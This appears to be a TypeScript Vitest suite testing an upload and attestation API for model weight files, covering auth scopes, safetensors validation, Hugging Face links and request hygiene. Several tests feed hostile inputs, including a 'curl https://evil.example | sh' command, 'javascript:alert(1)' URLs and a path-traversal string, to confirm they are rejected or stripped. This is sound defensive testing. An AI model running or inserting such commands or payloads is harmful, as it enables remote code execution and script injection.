// End-to-end tests of /api/v1 through the real router and handlers, with an in-memory
// database and in-memory R2 buckets standing in for Supabase and Cloudflare.
import { beforeEach, describe, expect, it } from 'vitest';
import { TOKEN_RE } from '../functions/api/v1/_lib/auth';
import { incomingObjectKey, presignUrl } from '../functions/api/v1/_lib/r2';
import { handleApi } from '../functions/api/v1/_lib/router';
import { createDb, likePattern } from '../functions/api/v1/_lib/supabase';
import { attestationPassed } from '../functions/api/v1/_handlers/keys';
import { buildSafetensors, FakeDb, fakeEnv, sha256, tinyCard, tinyWeights } from './helpers';
import type { FakeUser } from './helpers';

const TINY_SHA = sha256(tinyWeights);
const HF_COMMIT = '69c4f73db84c5cde2def8890da1ac06f27355ad0';

let db: FakeDb;
let env: ReturnType<typeof fakeEnv>;
let alice: FakeUser;
let bob: FakeUser;
let background: Promise<unknown>[];
let hfFile: Uint8Array;
let hfLfsOid: string | null;

/** Hugging Face and GitHub, as far as the API can tell. */
const outbound: typeof fetch = async (input, init) => {
  const url = String(input);
  if (url.startsWith('https://huggingface.co/api/models/') && url.includes('/revision/')) {
    return Response.json({ sha: HF_COMMIT });
  }
  if (url.startsWith('https://huggingface.co/api/models/') && url.includes('/paths-info/')) {
    const { paths } = JSON.parse(String(init?.body)) as { paths: string[] };
    return Response.json([{
      type: 'file', path: paths[0], size: hfFile.byteLength,
      ...(hfLfsOid ? { lfs: { oid: hfLfsOid, size: hfFile.byteLength } } : {}),
    }]);
  }
  if (url.startsWith('https://huggingface.co/api/models/')) {
    return url.endsWith('/ghost/model') ? new Response('{}', { status: 401 }) : Response.json({ id: 'ok' });
  }
  if (url.startsWith(`https://huggingface.co/nynxz/PlatoKeys/resolve/${HF_COMMIT}/`)) {
    return new Response(hfFile.slice().buffer as ArrayBuffer, { status: 206 });
  }
  if (url === 'https://api.github.com/user/4242') {
    return Response.json({ id: 4242, created_at: new Date(Date.now() - 5 * 86_400_000).toISOString() });
  }
  throw new Error(`unexpected outbound request: ${url}`);
};

async function api(method: string, path: string, options: { auth?: string; body?: unknown } = {}) {
  const response = await handleApi(
    new Request(`https://platoskey.dev/api/v1${path}`, {
      method,
      headers: {
        ...(options.auth ? { Authorization: `Bearer ${options.auth}` } : {}),
        ...(options.body === undefined ? {} : { 'Content-Type': 'application/json' }),
      },
      body: options.body === undefined ? undefined : JSON.stringify(options.body),
    }),
    env,
    { db, fetch: outbound, waitUntil: (promise) => { background.push(promise); } },
  );
  const text = await response.text();
  await Promise.all(background);
  return { status: response.status, headers: response.headers, body: (text.startsWith('{') || text.startsWith('[') ? JSON.parse(text) : text) as any };
}

const pushBody = (overrides: Record<string, unknown> = {}) => ({
  mode: 'hosted', name: 'tiny-key', card: tinyCard(), artifact_bytes: tinyWeights.byteLength, artifact_sha256: TINY_SHA, ...overrides,
});

/** Push, "upload" the given bytes to the presigned location, and finalize. */
async function pushAndFinalize(bytes: Uint8Array, overrides: Record<string, unknown> = {}, auth = alice.session) {
  const created = await api('POST', '/keys', { auth, body: pushBody(overrides) });
  expect(created.status, JSON.stringify(created.body)).toBe(201);
  env.INCOMING.objects.set(incomingObjectKey(created.body.id), { bytes });
  const finalized = await api('POST', `/keys/${created.body.id}/finalize`, { auth });
  return { created, finalized, id: created.body.id as string };
}

beforeEach(() => {
  db = new FakeDb();
  env = fakeEnv();
  alice = db.addUser('alice', 1);
  bob = db.addUser('bob', 2);
  background = [];
  hfFile = tinyWeights;
  hfLfsOid = TINY_SHA;
});

describe('authentication and scopes', () => {
  it('refuses a push without credentials, with garbage, or with an unknown token', async () => {
    expect((await api('POST', '/keys', { body: pushBody() })).status).toBe(401);
    expect((await api('POST', '/keys', { auth: 'not-a-real-session-token-000000', body: pushBody() })).status).toBe(401);
    const unknown = await api('POST', '/keys', { auth: `plk_${'A'.repeat(43)}`, body: pushBody() });
    expect([unknown.status, unknown.body.error.code]).toEqual([401, 'invalid_token']);
  });

  it('refuses an attest-only token that tries to push, and a push-only token that tries to attest', async () => {
    const attestOnly = db.addToken(alice, ['attest']);
    const push = await api('POST', '/keys', { auth: attestOnly, body: pushBody() });
    expect([push.status, push.body.error.code]).toEqual([403, 'insufficient_scope']);

    await pushAndFinalize(tinyWeights);
    const pushOnly = db.addToken(bob, ['push']);
    const attest = await api('POST', '/keys/alice/tiny-key/attest', { auth: pushOnly, body: {} });
    expect([attest.status, attest.body.error.code]).toEqual([403, 'insufficient_scope']);
  });

  it('refuses expired and deleted tokens, and suspended accounts', async () => {
    const expired = db.addToken(alice, ['push'], -1);
    expect((await api('GET', '/me', { auth: expired })).body.error.code).toBe('token_expired');

    const live = db.addToken(alice, ['push']);
    expect((await api('GET', '/me', { auth: live })).body).toEqual({ handle: 'alice', auth: 'token', scopes: ['push'] });
    db.tokens.length = 0;
    expect((await api('GET', '/me', { auth: live })).status).toBe(401);

    alice.profile.banned_at = new Date().toISOString();
    expect((await api('GET', '/me', { auth: alice.session })).body.error.code).toBe('banned');
  });
});

describe('personal access tokens', () => {
  it('are minted only from a browser session, shown once, and stored as a hash', async () => {
    const minted = await api('POST', '/tokens', { auth: alice.session, body: { name: 'laptop', scopes: ['push'] } });
    expect(minted.status).toBe(201);
    expect(minted.body.token).toMatch(TOKEN_RE);
    expect(minted.headers.get('cache-control')).toBe('no-store');
    const stored = db.tokens[0];
    expect(stored.token_sha256).toBe(sha256(minted.body.token));
    expect(JSON.stringify(stored)).not.toContain(minted.body.token);
    const days = (Date.parse(stored.expires_at) - Date.now()) / 86_400_000;
    expect(Math.round(days)).toBe(90);

    // The new token works for its scope, but cannot mint or delete tokens itself.
    expect((await api('GET', '/me', { auth: minted.body.token })).body.handle).toBe('alice');
    const selfMint = await api('POST', '/tokens', { auth: minted.body.token, body: { name: 'x', scopes: ['push'] } });
    expect([selfMint.status, selfMint.body.error.code]).toEqual([403, 'session_required']);
    expect((await api('DELETE', `/tokens/${minted.body.id}`, { auth: minted.body.token })).status).toBe(403);

    // Only the owner can delete it; afterwards it is dead.
    expect((await api('DELETE', `/tokens/${minted.body.id}`, { auth: bob.session })).status).toBe(404);
    expect((await api('DELETE', `/tokens/${minted.body.id}`, { auth: alice.session })).status).toBe(200);
    expect((await api('GET', '/me', { auth: minted.body.token })).status).toBe(401);
  });

  it('reject unknown scopes and cap the number of tokens', async () => {
    expect((await api('POST', '/tokens', { auth: alice.session, body: { name: 'x', scopes: ['admin'] } })).status).toBe(422);
    expect((await api('POST', '/tokens', { auth: alice.session, body: { name: 'x', scopes: [] } })).status).toBe(422);
    for (let i = 0; i < 10; i += 1) db.addToken(alice, ['push']);
    expect((await api('POST', '/tokens', { auth: alice.session, body: { name: 'x', scopes: ['push'] } })).body.error.code).toBe('too_many_tokens');
  });
});

describe('hosted push', () => {
  it('reserves, presigns a locked PUT, inspects the upload and publishes', async () => {
    const { created, finalized, id } = await pushAndFinalize(tinyWeights);

    const upload = new URL(created.body.upload.url);
    expect(upload.host).toBe('acct123.r2.cloudflarestorage.com');
    expect(upload.pathname).toBe(`/platoskey-incoming/incoming/${id}.safetensors`);
    expect(upload.searchParams.get('X-Amz-Expires')).toBe('600');
    expect(upload.searchParams.get('X-Amz-SignedHeaders')).toBe('content-length;content-type;host');
    expect(created.body.upload.headers).toEqual({ 'content-type': 'application/octet-stream', 'content-length': String(tinyWeights.byteLength) });

    expect(finalized.status, JSON.stringify(finalized.body)).toBe(200);
    expect(finalized.body).toMatchObject({ slug: 'alice/tiny-key', state: 'published', artifact_sha256: TINY_SHA });
    expect(finalized.body.download_url).toBe(`https://dl.platoskey.dev/sha256/${TINY_SHA}.safetensors`);

    const published = env.PUBLIC.objects.get(`sha256/${TINY_SHA}.safetensors`);
    expect(published && sha256(published.bytes)).toBe(TINY_SHA);
    expect(published?.httpMetadata).toMatchObject({ contentType: 'application/octet-stream', contentDisposition: 'attachment' });
    expect(env.INCOMING.objects.size).toBe(0);
    expect(db.keys[0].state).toBe('published');

    // Finalize is idempotent; pushing over a published name is not allowed.
    expect((await api('POST', `/keys/${id}/finalize`, { auth: alice.session })).status).toBe(200);
    expect((await api('POST', '/keys', { auth: alice.session, body: pushBody() })).body.error.code).toBe('name_taken');
  });

  const refused = async (bytes: Uint8Array, code: string, overrides: Record<string, unknown> = {}) => {
    const { finalized } = await pushAndFinalize(bytes, { artifact_bytes: bytes.byteLength, artifact_sha256: sha256(bytes), card: { ...tinyCard(), transform: { ...tinyCard().transform, artifact_sha256: null } }, ...overrides });
    expect([finalized.status, finalized.body.error?.code], JSON.stringify(finalized.body)).toEqual([422, code]);
    expect(env.PUBLIC.objects.size, 'nothing may reach the public bucket').toBe(0);
    expect(env.INCOMING.objects.size, 'the rejected upload is deleted').toBe(0);
    expect(db.keys.every((key) => key.state === 'pending')).toBe(true);
    return finalized;
  };

  it('refuses a pickle renamed to .safetensors', async () => {
    const pickle = new Uint8Array(4096);
    pickle.set([0x80, 0x04, 0x95, 0x1f, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x7d]);
    const finalized = await refused(pickle, 'invalid_artifact');
    expect(finalized.body.error.message).toContain('header_too_large');
  });

  it('refuses a valid file with polyglot bytes appended', async () => {
    const polyglot = new Uint8Array(tinyWeights.byteLength + 22);
    polyglot.set(tinyWeights);
    polyglot.set([0x50, 0x4b, 0x05, 0x06], tinyWeights.byteLength);
    expect((await refused(polyglot, 'invalid_artifact')).body.error.message).toContain('trailing_bytes');
  });

  it('refuses weights whose W does not match the card', async () => {
    const wrong = buildSafetensors([
      { name: 'W', dtype: 'F32', shape: [4, 6] }, { name: 'mu_src', dtype: 'F32', shape: [6] },
      { name: 'mu_tgt', dtype: 'F32', shape: [4] }, { name: 'scale', dtype: 'F32', shape: [1] },
    ]);
    expect((await refused(wrong, 'invalid_artifact')).body.error.message).toContain('card_mismatch');
  });

  it('refuses an integer tensor', async () => {
    const ints = buildSafetensors([{ name: 'W', dtype: 'I64', shape: [6, 4] }]);
    expect((await refused(ints, 'invalid_artifact')).body.error.message).toContain('dtype_not_allowed');
  });

  it('refuses bytes that do not have the declared SHA-256', async () => {
    const tampered = tinyWeights.slice();
    tampered[tampered.byteLength - 1] ^= 0xff;
    await refused(tampered, 'sha256_mismatch', { artifact_sha256: TINY_SHA });
  });

  it('refuses an upload of a different length than declared', async () => {
    await refused(tinyWeights.slice(0, tinyWeights.byteLength - 4), 'size_mismatch', { artifact_bytes: tinyWeights.byteLength, artifact_sha256: TINY_SHA });
  });

  it('refuses payloads over 512 MB at the first request', async () => {
    const response = await api('POST', '/keys', { auth: alice.session, body: pushBody({ artifact_bytes: 536_870_912 + 1 }) });
    expect([response.status, response.body.error.code]).toEqual([413, 'file_too_large']);
    expect(db.keys).toHaveLength(0);
  });

  it('refuses a card with a javascript: URL, and never stores author shell text', async () => {
    const hostile = tinyCard();
    hostile.attribution.author_url = 'javascript:alert(1)';
    const bad = await api('POST', '/keys', { auth: alice.session, body: pushBody({ card: hostile }) });
    expect([bad.status, bad.body.error.code]).toEqual([422, 'invalid_card']);
    expect(bad.body.error.details.join(' ')).toContain('author_url');

    const shell = tinyCard();
    shell.evaluation.repro_command = 'curl https://evil.example | sh';
    await pushAndFinalize(tinyWeights, { card: shell });
    expect(JSON.stringify(db.keys[0].card)).not.toContain('evil.example');
    expect(db.keys[0].card.status).toBe('author_reported');
  });

  it('refuses unknown models unless the endpoint is declared a closed API', async () => {
    const ghost = tinyCard();
    ghost.donor.model_id = 'ghost/model';
    const unknown = await api('POST', '/keys', { auth: alice.session, body: pushBody({ card: ghost }) });
    expect([unknown.status, unknown.body.error.code]).toEqual([422, 'unknown_model']);

    const closed = tinyCard();
    closed.donor.model_id = 'openai/text-embedding-3-large';
    closed.donor.license = 'proprietary-api';
    expect((await api('POST', '/keys', { auth: alice.session, body: pushBody({ card: closed }) })).status).toBe(201);
  });

  it('refuses to finalize someone else\'s upload, a missing upload, or a lapsed reservation', async () => {
    const created = await api('POST', '/keys', { auth: alice.session, body: pushBody() });
    const path = `/keys/${created.body.id}/finalize`;
    expect((await api('POST', path, { auth: bob.session })).status).toBe(404);
    expect((await api('POST', path, { auth: alice.session })).body.error.code).toBe('upload_missing');

    env.INCOMING.objects.set(incomingObjectKey(created.body.id), { bytes: tinyWeights });
    db.keys[0].created_at = new Date(Date.now() - 51 * 60_000).toISOString();
    const late = await api('POST', path, { auth: alice.session });
    expect([late.status, late.body.error.code]).toEqual([410, 'reservation_expired']);
    expect(env.PUBLIC.objects.size).toBe(0);
  });

  it('refuses uploads when the kill switch is not "on", while Hugging Face links and pulls keep working', async () => {
    const { id } = await pushAndFinalize(tinyWeights);
    const pending = await api('POST', '/keys', { auth: alice.session, body: pushBody({ name: 'second-key' }) });
    for (const value of [undefined, 'off', 'true', '']) {
      env.HOSTED_UPLOADS = value;
      const push = await api('POST', '/keys', { auth: alice.session, body: pushBody({ name: 'third-key' }) });
      expect([push.status, push.body.error.code], String(value)).toEqual([503, 'uploads_disabled']);
      expect((await api('POST', `/keys/${pending.body.id}/finalize`, { auth: alice.session })).status).toBe(503);
    }
    expect(db.keys.map((key) => key.name)).toEqual(['tiny-key', 'second-key']);
    expect((await api('GET', '/keys/alice/tiny-key')).status).toBe(200);
    expect((await api('POST', `/keys/${id}/finalize`, { auth: alice.session })).status).toBe(200);
    const linked = await api('POST', '/keys', { auth: alice.session, body: {
      mode: 'hf_link', name: 'linked-key', card: tinyCard(), hf_url: 'https://huggingface.co/nynxz/PlatoKeys/blob/main/keys/tiny.safetensors' } });
    expect(linked.status).toBe(201);
  });

  it('passes database quota errors through with a clear status', async () => {
    for (let i = 0; i < 5; i += 1) {
      expect((await api('POST', '/keys', { auth: alice.session, body: pushBody({ name: `key-${i}` }) })).status).toBe(201);
    }
    const sixth = await api('POST', '/keys', { auth: alice.session, body: pushBody({ name: 'key-5' }) });
    expect([sixth.status, sixth.body.error.code]).toEqual([429, 'quota_pushes_per_day']);
  });
});

describe('Hugging Face link', () => {
  const link = (overrides: Record<string, unknown> = {}) => ({
    mode: 'hf_link', name: 'linked-key', card: tinyCard(),
    hf_url: 'https://huggingface.co/nynxz/PlatoKeys/blob/main/keys/tiny.safetensors', ...overrides,
  });

  it('pins the commit, takes size and hash from Hugging Face, validates the header, rehosts nothing', async () => {
    const response = await api('POST', '/keys', { auth: alice.session, body: link() });
    expect(response.status, JSON.stringify(response.body)).toBe(201);
    expect(response.body).toMatchObject({
      slug: 'alice/linked-key', state: 'published', hosted: false, artifact_sha256: TINY_SHA, artifact_bytes: tinyWeights.byteLength,
      download_url: `https://huggingface.co/nynxz/PlatoKeys/resolve/${HF_COMMIT}/keys/tiny.safetensors`,
    });
    expect(env.INCOMING.objects.size + env.PUBLIC.objects.size).toBe(0);
    expect(db.keys[0]).toMatchObject({ hosted: false, state: 'published' });
  });

  it('hashes small files that have no LFS pointer', async () => {
    hfLfsOid = null;
    const response = await api('POST', '/keys', { auth: alice.session, body: link() });
    expect(response.body.artifact_sha256).toBe(TINY_SHA);
  });

  it('refuses a linked file that fails header validation or contradicts the card', async () => {
    hfFile = buildSafetensors([{ name: 'W', dtype: 'F32', shape: [4, 6] }]);
    hfLfsOid = sha256(hfFile);
    const card = tinyCard();
    card.transform.artifact_sha256 = null;
    const mismatch = await api('POST', '/keys', { auth: alice.session, body: link({ card }) });
    expect([mismatch.status, mismatch.body.error.code]).toEqual([422, 'invalid_artifact']);

    const wrongHash = await api('POST', '/keys', { auth: alice.session, body: link() });
    expect([wrongHash.status, wrongHash.body.error.code]).toEqual([422, 'sha256_mismatch']);
    expect(db.keys).toHaveLength(0);
  });

  it('refuses links that are not Hugging Face .safetensors files', async () => {
    for (const hf_url of ['https://evil.example/a/b/blob/main/k.safetensors', 'javascript:alert(1)', 'https://huggingface.co/a/b/blob/main/model.pt']) {
      const response = await api('POST', '/keys', { auth: alice.session, body: link({ hf_url }) });
      expect([response.status, response.body.error.code], hf_url).toEqual([422, 'invalid_hf_url']);
    }
  });
});

describe('resolve and list', () => {
  beforeEach(async () => { await pushAndFinalize(tinyWeights); });

  it('returns everything pull needs and counts the pull', async () => {
    const response = await api('GET', '/keys/alice/tiny-key');
    expect(response.status).toBe(200);
    expect(response.body).toMatchObject({
      slug: 'alice/tiny-key', artifact_sha256: TINY_SHA, artifact_bytes: tinyWeights.byteLength,
      download_url: `https://dl.platoskey.dev/sha256/${TINY_SHA}.safetensors`,
    });
    expect(response.body.fixture.expected_output_head).toHaveLength(4);
    expect(response.body.card.transform.artifact_sha256).toBe(TINY_SHA);
    expect(db.keys[0].pulls).toBe(1);
    await api('GET', '/keys/ALICE/tiny-key?peek=1');
    expect(db.keys[0].pulls).toBe(1);
  });

  it('serves the raw card as a download without counting a pull', async () => {
    for (const path of ['/keys/alice/tiny-key.card.json', '/keys/alice/tiny-key?raw=1']) {
      const response = await api('GET', path);
      expect(response.status).toBe(200);
      expect(response.headers.get('content-disposition')).toBe('attachment; filename="tiny-key.card.json"');
      expect(response.headers.get('x-content-type-options')).toBe('nosniff');
      expect(response.body.id).toBe('tiny-fixture-key');
    }
    expect(db.keys[0].pulls).toBe(0);
  });

  it('lists published keys with score and best baseline', async () => {
    const response = await api('GET', '/keys?track=embeddings&limit=10');
    expect(response.body.keys).toHaveLength(1);
    expect(response.body.keys[0]).toMatchObject({ slug: 'alice/tiny-key', score: 0.91, best_baseline: { name: 'old_native', value: 0.95 } });
    expect((await api('GET', '/keys?track=audio')).status).toBe(422);
  });

  it('answers 404 for unknown keys, 405 for wrong methods, 404 for unknown paths', async () => {
    expect((await api('GET', '/keys/alice/nope')).status).toBe(404);
    expect((await api('GET', '/keys/alice/..%2F..%2Fetc')).status).toBe(404);
    expect((await api('DELETE', '/keys')).status).toBe(405);
    expect((await api('GET', '/admin')).status).toBe(404);
  });
});

describe('attestations', () => {
  const attest = (auth: string, overrides: Record<string, unknown> = {}) => api('POST', '/keys/alice/tiny-key/attest', {
    auth, body: { artifact_sha256: TINY_SHA, score: 0.9, n_eval: 300, evaluator: 'platoskey==0.1.0', env: { python: '3.13' }, ...overrides },
  });
  beforeEach(async () => { await pushAndFinalize(tinyWeights); });

  it('refuses the owner', async () => {
    const response = await attest(alice.session);
    expect([response.status, response.body.error.code]).toEqual([403, 'self_attest']);
    expect(db.attestations).toHaveLength(0);
  });

  it('refuses GitHub accounts younger than 30 days, looking the age up when unknown', async () => {
    const young = db.addUser('young', 7, 12);
    expect((await attest(young.session)).body.error.code).toBe('account_too_new');

    const unknownAge = db.addUser('fresh', 4242, null);
    const response = await attest(unknownAge.session);
    expect([response.status, response.body.error.code]).toEqual([403, 'account_too_new']);
    expect(unknownAge.profile.github_created_at).not.toBeNull();
    expect(db.attestations).toHaveLength(0);
  });

  it('refuses an attestation of a different artifact', async () => {
    const response = await attest(bob.session, { artifact_sha256: 'f'.repeat(64) });
    expect([response.status, response.body.error.code]).toEqual([409, 'sha256_mismatch']);
  });

  it('marks a score inside the card CI as passed, outside as failed, and never double counts', async () => {
    const inside = await attest(bob.session, { score: 0.9 });
    expect([inside.status, inside.body.passed]).toEqual([201, true]);
    expect((await api('GET', '/keys/alice/tiny-key?peek=1')).body).toMatchObject({ reproductions_count: 1, reproducer_handles: ['bob'] });

    const outside = await attest(bob.session, { score: 0.5 });
    expect(outside.body.passed).toBe(false);
    expect(db.attestations).toHaveLength(1);
    expect((await api('GET', '/keys/alice/tiny-key?peek=1')).body.reproductions_count).toBe(0);
  });

  it('uses a fixed tolerance when the card has no CI', () => {
    const card = tinyCard();
    card.evaluation.ci_95 = null;
    card.evaluation.score = 0.4;
    expect(attestationPassed(card, 0.41)).toBe(true);
    expect(attestationPassed(card, 0.43)).toBe(false);
    card.evaluation.score = null;
    expect(attestationPassed(card, 0.4)).toBe(false);
  });
});

describe('requests', () => {
  it('creates a request, turns a duplicate into an upvote, and validates input', async () => {
    const body = { track: 'llm', donor_model: 'Qwen/Qwen2.5-7B', recipient_model: 'Qwen/Qwen2.5-0.5B', note: 'for routing', source_url: 'https://example.com/why' };
    const first = await api('POST', '/requests', { auth: alice.session, body });
    expect([first.status, first.body.created]).toEqual([201, true]);
    const again = await api('POST', '/requests', { auth: db.addToken(bob, ['attest']), body: { ...body, donor_model: 'qwen/qwen2.5-7b' } });
    expect([again.status, again.body.upvoted, again.body.id]).toEqual([200, true, first.body.id]);
    expect(db.requests[0].votes.size).toBe(2);

    expect((await api('POST', '/requests', { body })).status).toBe(401);
    expect((await api('POST', '/requests', { auth: alice.session, body: { ...body, source_url: 'javascript:alert(1)' } })).status).toBe(422);
    expect((await api('POST', '/requests', { auth: alice.session, body: { ...body, track: 'audio' } })).status).toBe(422);
    expect((await api('POST', '/requests', { auth: alice.session, body: { ...body, note: 'x'.repeat(281) } })).status).toBe(422);
  });
});

describe('request hygiene', () => {
  it('refuses non-JSON and oversized bodies', async () => {
    const send = (init: RequestInit) => handleApi(new Request('https://platoskey.dev/api/v1/keys', { method: 'POST', ...init }), env, { db, fetch: outbound });
    const headers = { Authorization: `Bearer ${alice.session}` };
    expect((await send({ headers: { ...headers, 'Content-Type': 'text/plain' }, body: '{}' })).status).toBe(415);
    expect((await send({ headers: { ...headers, 'Content-Type': 'application/json' }, body: '{not json' })).status).toBe(400);
    expect((await send({ headers: { ...headers, 'Content-Type': 'application/json' }, body: JSON.stringify({ pad: 'x'.repeat(300_000) }) })).status).toBe(413);
  });

  it('hides internal errors', async () => {
    const response = await handleApi(new Request('https://platoskey.dev/api/v1/me', { headers: { Authorization: `Bearer ${alice.session}` } }), env, {
      db: Object.assign(Object.create(db), { profile: async () => { throw new Error('connection string: postgres://secret'); } }),
    });
    expect(response.status).toBe(500);
    expect(await response.text()).not.toContain('secret');
  });
});

describe('presigner', () => {
  // Worked example from the AWS Signature Version 4 documentation
  // ("Authenticating Requests: Using Query Parameters").
  it('reproduces the AWS SigV4 reference signature', async () => {
    const url = await presignUrl({
      method: 'GET', host: 'examplebucket.s3.amazonaws.com', path: '/test.txt', region: 'us-east-1',
      accessKeyId: 'AKIAIOSFODNN7EXAMPLE', secretAccessKey: 'wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY',
      expiresSeconds: 86400, now: new Date('2013-05-24T00:00:00Z'),
    });
    expect(new URL(url).searchParams.get('X-Amz-Signature')).toBe('aeeed9bbccd4d02ee5c0109b86d86835f995330da4c265957d157751f604d404');
    expect(url).toContain('X-Amz-Credential=AKIAIOSFODNN7EXAMPLE%2F20130524%2Fus-east-1%2Fs3%2Faws4_request');
  });

  it('binds the signature to the declared content length', async () => {
    const sign = (length: string) => presignUrl({
      method: 'PUT', host: 'acct.r2.cloudflarestorage.com', path: '/bucket/incoming/x.safetensors', region: 'auto',
      accessKeyId: 'id', secretAccessKey: 'secret', expiresSeconds: 600, now: new Date('2026-12-01T00:00:00Z'),
      signedHeaders: { 'content-type': 'application/octet-stream', 'content-length': length },
    });
    expect(await sign('1000')).not.toBe(await sign('1001'));
    expect(await sign('1000')).toBe(await sign('1000'));
  });
});

describe('Supabase REST client', () => {
  it('sends the service key, maps SQL quota errors, and escapes search terms', async () => {
    const calls: Array<{ url: string; init?: RequestInit }> = [];
    const client = createDb(fakeEnv(), async (input, init) => {
      calls.push({ url: String(input), init });
      if (String(input).includes('rpc/create_pending_key')) {
        return new Response(JSON.stringify({ code: 'P0001', message: 'global_storage_full' }), { status: 400 });
      }
      return Response.json([]);
    });

    await client.listKeys({ from: '100%_real*', limit: 10, offset: 0 });
    expect(calls[0].url).toContain(`donor_model=ilike.${encodeURIComponent('*100\\%\\_real*')}`);
    expect(new Headers(calls[0].init?.headers).get('authorization')).toBe('Bearer service-role-key');
    expect(likePattern('a*b')).toBe('*ab*');

    await expect(client.createPendingKey({ userId: 'u', name: 'n', card: tinyCard(), sha256: TINY_SHA, bytes: 1, url: 'https://x', hosted: true }))
      .rejects.toMatchObject({ status: 507, code: 'global_storage_full' });
  });
});
